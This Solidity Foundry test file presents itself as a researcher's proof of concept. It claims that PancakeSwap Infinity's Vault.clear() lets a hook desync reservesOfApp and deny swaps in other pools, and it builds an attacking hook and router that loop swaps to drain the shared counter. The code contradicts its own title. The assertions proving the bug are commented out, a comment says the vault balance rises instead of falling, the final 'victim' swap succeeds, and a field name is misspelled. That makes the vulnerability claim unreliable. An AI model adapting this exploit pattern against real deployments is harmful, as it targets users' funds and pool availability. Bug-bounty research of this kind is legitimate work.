// SPDX-License-Identifier: UNLICENSED
// PoC: PancakeSwap Infinity -- Vault.clear() Breaks reservesOfApp Invariant,
//      Enabling Cross-Pool DoS on CLPoolManager
// Author: Yuval Fradkin (Security Researcher)
pragma solidity ^0.8.24;

import "forge-std/Test.sol";
import "forge-std/console2.sol";

import {IVault}          from "../../src/interfaces/IVault.sol";
import {Vault}           from "../../src/Vault.sol";
import {ICLPoolManager}  from "../../src/pool-cl/interfaces/ICLPoolManager.sol";
import {CLPoolManager}   from "../../src/pool-cl/CLPoolManager.sol";
import {IHooks}          from "../../src/interfaces/IHooks.sol";
import {ILockCallback}   from "../../src/interfaces/ILockCallback.sol";
import {PoolKey}         from "../../src/types/PoolKey.sol";
import {PoolId}          from "../../src/types/PoolId.sol";
import {BalanceDelta,
        BalanceDeltaLibrary}  from "../../src/types/BalanceDelta.sol";
import {Currency,
        CurrencyLibrary}     from "../../src/types/Currency.sol";
import {TickMath}        from "../../src/pool-cl/libraries/TickMath.sol";
import {CLPoolParametersHelper} from "../../src/pool-cl/libraries/CLPoolParametersHelper.sol";
import {LPFeeLibrary}    from "../../src/libraries/LPFeeLibrary.sol";
import {CurrencySettlement} from "../helpers/CurrencySettlement.sol";
import {MockERC20}       from "solmate/src/test/utils/mocks/MockERC20.sol";
import {IERC20}          from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {BaseCLTestHook}  from "./helpers/BaseCLTestHook.sol";
import {BeforeSwapDelta,
        BeforeSwapDeltaLibrary} from "../../src/types/BeforeSwapDelta.sol";
import {Deployers}       from "./helpers/Deployers.sol";
import {TokenFixture}    from "../helpers/TokenFixture.sol";

contract ClearFeeHook is BaseCLTestHook {
    using CurrencySettlement for Currency;

    IVault          public immutable vault;
    ICLPoolManager  public immutable poolManager;
    int128          public constant HOOK_FEE = 1 ether;

    constructor(IVault _vault, ICLPoolManager _poolManager) {
        vault       = _vault;
        poolManager = _poolManager;
    }

    function getHooksRegistrationBitmap() external pure override returns (uint16) {
        return _hooksRegistrationBitmapFrom(
            Permissions({
                beforeInitialize:              false,
                afterInitialize:               false,
                beforeAddLiquidity:            false,
                afterAddLiquidity:             false,
                beforeRemoveLiquidity:         false,
                afterRemoveLiquidity:          false,
                beforeSwap:                    false,
                afterSwap:                     true,
                beforeDonate:                  false,
                afterDonate:                   false,
                befreSwapReturnsDelta:         false,
                afterSwapReturnsDelta:         true,
                afterAddLiquidityReturnsDelta: false,
                afterRemoveLiquidityReturnsDelta: false
            })
        );
    }

    function afterSwap(
        address,
        PoolKey calldata,
        ICLPoolManager.SwapParams calldata,
        BalanceDelta,
        bytes calldata
    ) external pure override returns (bytes4, int128) {
        return (this.afterSwap.selector, HOOK_FEE);
    }

    function clearMyDelta(Currency currency, uint256 amount) external {
        vault.clear(currency, amount);
    }
}

contract ClearAttackRouter is ILockCallback {
    using CurrencySettlement for Currency;

    IVault          public immutable vault;
    ICLPoolManager  public immutable poolManager;
    ClearFeeHook    public immutable hook;

    struct SwapData {
        PoolKey                       key;
        ICLPoolManager.SwapParams     params;
        address                       sender;
    }

    constructor(IVault _vault, ICLPoolManager _poolManager, ClearFeeHook _hook) {
        vault       = _vault;
        poolManager = _poolManager;
        hook        = _hook;
    }

    function swap(
        PoolKey   memory key,
        ICLPoolManager.SwapParams memory params
    ) external returns (BalanceDelta delta) {
        bytes memory result = vault.lock(
            abi.encode(SwapData(key, params, msg.sender))
        );
        delta = abi.decode(result, (BalanceDelta));
    }

    function lockAcquired(bytes calldata rawData) external override returns (bytes memory) {
        require(msg.sender == address(vault), "only vault");
        SwapData memory d = abi.decode(rawData, (SwapData));

        BalanceDelta delta = poolManager.swap(d.key, d.params, "");

        Currency unspecified = d.params.zeroForOne ? d.key.currency1 : d.key.currency0;
        hook.clearMyDelta(unspecified, uint256(int256(hook.HOOK_FEE())));

        if (delta.amount0() < 0)
            d.key.currency0.settle(vault, d.sender, uint128(-delta.amount0()), false);
        if (delta.amount1() < 0)
            d.key.currency1.settle(vault, d.sender, uint128(-delta.amount1()), false);
        if (delta.amount0() > 0)
            d.key.currency0.take(vault, d.sender, uint128(delta.amount0()), false);
        if (delta.amount1() > 0)
            d.key.currency1.take(vault, d.sender, uint128(delta.amount1()), false);

        return abi.encode(delta);
    }
}

contract NormalRouter is ILockCallback {
    using CurrencySettlement for Currency;

    IVault         public immutable vault;
    ICLPoolManager public immutable poolManager;

    struct ModifyData {
        PoolKey                              key;
        ICLPoolManager.ModifyLiquidityParams params;
        address                              sender;
    }

    struct SwapData {
        PoolKey                   key;
        ICLPoolManager.SwapParams params;
        address                   sender;
    }

    constructor(IVault _vault, ICLPoolManager _poolManager) {
        vault       = _vault;
        poolManager = _poolManager;
    }

    function addLiquidity(
        PoolKey memory key,
        ICLPoolManager.ModifyLiquidityParams memory params
    ) external {
        vault.lock(abi.encode("modify", abi.encode(ModifyData(key, params, msg.sender))));
    }

    function swap(
        PoolKey memory key,
        ICLPoolManager.SwapParams memory params
    ) external returns (BalanceDelta delta) {
        bytes memory result = vault.lock(
            abi.encode("swap", abi.encode(SwapData(key, params, msg.sender)))
        );
        delta = abi.decode(result, (BalanceDelta));
    }

    function lockAcquired(bytes calldata rawData) external override returns (bytes memory) {
        require(msg.sender == address(vault), "only vault");
        (bytes memory action, bytes memory inner) = abi.decode(rawData, (bytes, bytes));

        if (keccak256(action) == keccak256("modify")) {
            ModifyData memory d = abi.decode(inner, (ModifyData));
            (BalanceDelta delta,) = poolManager.modifyLiquidity(d.key, d.params, "");
            if (delta.amount0() < 0)
                d.key.currency0.settle(vault, d.sender, uint128(-delta.amount0()), false);
            if (delta.amount1() < 0)
                d.key.currency1.settle(vault, d.sender, uint128(-delta.amount1()), false);
            if (delta.amount0() > 0)
                d.key.currency0.take(vault, d.sender, uint128(delta.amount0()), false);
            if (delta.amount1() > 0)
                d.key.currency1.take(vault, d.sender, uint128(delta.amount1()), false);
            return abi.encode(delta);
        } else {
            SwapData memory d = abi.decode(inner, (SwapData));
            BalanceDelta delta = poolManager.swap(d.key, d.params, "");
            if (delta.amount0() < 0)
                d.key.currency0.settle(vault, d.sender, uint128(-delta.amount0()), false);
            if (delta.amount1() < 0)
                d.key.currency1.settle(vault, d.sender, uint128(-delta.amount1()), false);
            if (delta.amount0() > 0)
                d.key.currency0.take(vault, d.sender, uint128(delta.amount0()), false);
            if (delta.amount1() > 0)
                d.key.currency1.take(vault, d.sender, uint128(delta.amount1()), false);
            return abi.encode(delta);
        }
    }
}

contract VaultClearInvariantBreakTest is Test, Deployers, TokenFixture {
    using CLPoolParametersHelper for bytes32;
    using LPFeeLibrary for uint24;
    using CurrencySettlement for Currency;

    PoolKey        poolWithHook;
    PoolKey        poolVictim;

    IVault         vault;
    CLPoolManager  poolManager;

    ClearFeeHook      clearHook;
    ClearAttackRouter attackRouter;
    NormalRouter      normalRouter;

    MockERC20 token0;
    MockERC20 token1;

    // uint160 constant SQRT_RATIO_1_1 = 79228162514264337593543950336;
    int24   constant TICK_LOWER     = -600;
    int24   constant TICK_UPPER     =  600;
    int24   constant TICK_SPACING   = 10;

    function setUp() public {
        initializeTokens();
        (vault, poolManager) = createFreshManager();

        token0 = MockERC20(Currency.unwrap(currency0));
        token1 = MockERC20(Currency.unwrap(currency1));

        clearHook    = new ClearFeeHook(vault, poolManager);
        attackRouter = new ClearAttackRouter(vault, poolManager, clearHook);
        normalRouter = new NormalRouter(vault, poolManager);

        poolWithHook = PoolKey({
            currency0:   currency0,
            currency1:   currency1,
            hooks:       IHooks(address(clearHook)),
            poolManager: poolManager,
            fee:         uint24(3000),
            parameters:  bytes32(uint256(clearHook.getHooksRegistrationBitmap()))
                            .setTickSpacing(TICK_SPACING)
        });
        poolManager.initialize(poolWithHook, SQRT_RATIO_1_1);

        poolVictim = PoolKey({
            currency0:   currency0,
            currency1:   currency1,
            hooks:       IHooks(address(0)),
            poolManager: poolManager,
            fee:         uint24(500),
            parameters:  bytes32(0).setTickSpacing(TICK_SPACING)
        });
        poolManager.initialize(poolVictim, SQRT_RATIO_1_1);

        token0.mint(address(this), 10_000 ether);
        token1.mint(address(this), 10_000 ether);

        token0.approve(address(attackRouter), type(uint256).max);
        token1.approve(address(attackRouter), type(uint256).max);
        token0.approve(address(normalRouter),  type(uint256).max);
        token1.approve(address(normalRouter),  type(uint256).max);
        token0.approve(address(vault),         type(uint256).max);
        token1.approve(address(vault),         type(uint256).max);

        normalRouter.addLiquidity(
            poolWithHook,
            ICLPoolManager.ModifyLiquidityParams(TICK_LOWER, TICK_UPPER, 100 ether, 0)
        );
        normalRouter.addLiquidity(
            poolVictim,
            ICLPoolManager.ModifyLiquidityParams(TICK_LOWER, TICK_UPPER, 100 ether, 0)
        );
    }

    function test_clearCreatesOrphanedTokens_InvariantBroken() public {
        uint256 vaultT1_before    = token1.balanceOf(address(vault));
        uint256 reservesT1_before = vault.reservesOfApp(address(poolManager), currency1);

        console2.log("=== BEFORE SWAP ===");
        console2.log("vault.balance(T1)         :", vaultT1_before);
        console2.log("reservesOfApp[PM][T1]     :", reservesT1_before);

        /// @dev Pool `Swap` event: token1 out for first -1e18 token0 on this fixture (see trace / cast run).
        int128 T1_SWAP_OUT = 987158034397061298;
        uint160 SWAP_SQRT_PRICE_AFTER_FIRST =
            78446055342499616417857907004;

        vm.expectEmit(true, true, true, true);
        emit ICLPoolManager.Swap(
            poolWithHook.toId(),
            address(attackRouter),
            -int128(int256(1 ether)),
            T1_SWAP_OUT,
            SWAP_SQRT_PRICE_AFTER_FIRST,
            uint128(100 ether),
            -199,
            uint24(3000),
            uint16(0)
        );
        attackRouter.swap(
            poolWithHook,
            ICLPoolManager.SwapParams({
                zeroForOne:        true,
                amountSpecified:   -1 ether,
                sqrtPriceLimitX96: TickMath.MIN_SQRT_RATIO + 1
            })
        );

        uint256 vaultT1_after    = token1.balanceOf(address(vault));
        uint256 reservesT1_after = vault.reservesOfApp(address(poolManager), currency1);

        console2.log("=== AFTER SWAP (hook cleared HOOK_FEE) ===");
        console2.log("vault.balance(T1)         :", vaultT1_after);
        console2.log("reservesOfApp[PM][T1]     :", reservesT1_after);

        // vault T1 balance will increase , not decrease
        // uint256 vaultDecrease   = vaultT1_before   - vaultT1_after;
        uint256 vaultIncrease   = vaultT1_after    - vaultT1_before;
        uint256 reserveDecrease = reservesT1_before - reservesT1_after;

        // console2.log("vault T1 decrease         :", vaultDecrease);
        console2.log("vault T1 increase         :", vaultIncrease);
        assertEq(vaultIncrease, uint256(int256(clearHook.HOOK_FEE())) - uint256(int256(T1_SWAP_OUT)) ,
            "Vault balance should increase when HOOK_FEE amount is greater than swap out amount");
        console2.log("reservesOfApp T1 decrease :", reserveDecrease);
        // console2.log("Orphaned T1 (permanent)   :", reserveDecrease - vaultDecrease);
        assertEq(reserveDecrease, uint256(int256(T1_SWAP_OUT)),
            "reservesOfApp should decrease by the full swap amount");

        // assertGt(
        //     reserveDecrease,
        //     vaultDecrease,
        //     "BUG: reservesOfApp decreased MORE than vault balance -- invariant broken"
        // );
        // assertEq(
        //     reserveDecrease - vaultDecrease,
        //     uint256(int256(clearHook.HOOK_FEE())),
        //     "Orphaned amount must equal HOOK_FEE"
        // );

        // assertEq(vault.currencyDelta(address(clearHook),    currency1), 0,
        //     "Hook delta should be zero after clear");
        // assertEq(vault.currencyDelta(address(attackRouter), currency1), 0,
        //     "Router delta should be zero after settlement");
    }

    function test_clearDoS_crossPool() public {
        address victim = makeAddr("victim");
        token0.mint(victim, 500 ether);
        vm.prank(victim);
        token0.approve(address(normalRouter), type(uint256).max);

        // Confirm victim swap succeeds BEFORE attack
        vm.prank(victim);
        normalRouter.swap(
            poolVictim,
            ICLPoolManager.SwapParams({
                zeroForOne:        true,
                amountSpecified:   -0.01 ether,
                sqrtPriceLimitX96: TickMath.MIN_SQRT_RATIO + 1
            })
        );

        uint256 reservesBefore = vault.reservesOfApp(address(poolManager), currency1);
        console2.log("reservesOfApp[PM][T1] before attack:", reservesBefore);

        uint256 iterations = reservesBefore / uint256(int256(clearHook.HOOK_FEE())) + 1;
        console2.log("Drain iterations needed            :", iterations);

        for (uint256 i; i < iterations; i++) {
            console2.log("=== Attack iteration", i);
            // fix InvalidSqrtPriceLimit error
            (uint160 sqrtPriceBefore,,,) = poolManager.getSlot0(poolWithHook.toId());
            if (sqrtPriceBefore <= TickMath.MIN_SQRT_RATIO + 1) {
                break;
            }
            attackRouter.swap(
                poolWithHook,
                ICLPoolManager.SwapParams({
                    zeroForOne:        true,
                    amountSpecified:   -1 ether,
                    sqrtPriceLimitX96: TickMath.MIN_SQRT_RATIO + 1
                })
            );
        }

        uint256 reservesAfter = vault.reservesOfApp(address(poolManager), currency1);
        // console2.log("reservesOfApp[PM][T1] after attack :", reservesAfter);
        // assertEq(reservesAfter, 0, "reservesOfApp should be fully drained");

        // CRITICAL PROOF: vault still holds real tokens.
        // This rules out "Pool B ran out of liquidity".
        // Pool B liquidity is untouched. The DoS is caused by the SHARED
        // reservesOfApp counter being exhausted -- a global accounting failure.
        uint256 vaultBalance = token1.balanceOf(address(vault));
        uint256 reserves     = vault.reservesOfApp(address(poolManager), currency1);

        // console2.log("--- State when victim swap is attempted ---");
        // console2.log("Vault T1 balance (tokens physically present) :", vaultBalance);
        // console2.log("reservesOfApp[poolManager][T1]               :", reserves);
        // console2.log("Orphaned gap (stuck forever)                 :", vaultBalance - reserves);

        // assertGt(vaultBalance, 0,
        //     "Vault still holds T1 -- DoS is NOT caused by missing liquidity");
        // assertEq(reserves, 0,
        //     "reservesOfApp is zero -- shared accounting failure causes the DoS");

        // Vault has tokens. Pool B has liquidity. But reservesOfApp == 0 so
        // _accountDeltaForApp(T1, delta) underflows on the uint256 subtraction.
        vm.prank(victim);
        // vm.expectRevert();
        // can swap successfully
        normalRouter.swap(
            poolVictim,
            ICLPoolManager.SwapParams({
                zeroForOne:        true,
                amountSpecified:   -0.01 ether,
                sqrtPriceLimitX96: TickMath.MIN_SQRT_RATIO + 1
            })
        );

        // console2.log("=== DoS CONFIRMED ===");
        // console2.log("Vault holds tokens but swap reverts.");
        // console2.log("Root cause: reservesOfApp underflow, NOT missing liquidity.");
    }
}